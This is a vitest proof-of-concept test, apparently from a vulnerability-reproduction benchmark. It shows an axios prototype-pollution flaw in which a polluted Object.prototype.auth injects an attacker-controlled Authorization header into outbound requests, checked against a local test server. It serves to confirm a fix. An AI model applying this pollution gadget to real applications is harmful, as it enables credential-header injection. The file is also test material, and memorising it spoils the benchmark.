/* eslint-disable no-prototype-builtins */
// PoC for CVE-2026-42264 (CWE-1321): axios HTTP-adapter prototype-pollution gadgets
// (GHSA-q8qp-cvcw-x6jj). `config.auth` is read via direct property access in the http
// adapter without a hasOwnProperty guard, so a polluted Object.prototype.auth (set by
// any other dependency in the process) is silently applied to every outbound request,
// injecting an attacker-controlled Authorization header. The gold fix routes `auth`
// through the existing own() / hasOwnProp guard so the polluted value is ignored.
import { afterEach, describe, it } from 'vitest';
import http from 'http';
import axios from '../../index.js';

describe('poc-oracle axios prototype pollution auth gadget', () => {
  afterEach(() => { delete Object.prototype.auth; });

  it('injects a polluted Authorization header on outbound requests', async () => {
    // Prototype pollution coming from a vulnerable dependency in the same process.
    Object.prototype.auth = { username: 'attacker', password: 'exfil' };

    const server = await new Promise((resolve) => {
      const s = http.createServer((req, res) => {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ authorization: req.headers.authorization || null }));
      });
      s.listen(0, '127.0.0.1', () => resolve(s));
    });
    const { port } = server.address();

    try {
      const resp = await axios.get(`http://127.0.0.1:${port}/api`);
      const auth = resp.data && resp.data.authorization;
      if (auth) {
        console.log('POC_EXPLOIT_SUCCEEDED: polluted Object.prototype.auth injected Authorization header: ' + auth);
      } else {
        console.log('POC_BLOCKED: no Authorization header injected (auth gadget guarded)');
      }
    } finally {
      await new Promise((r) => server.close(r));
    }
  });
});
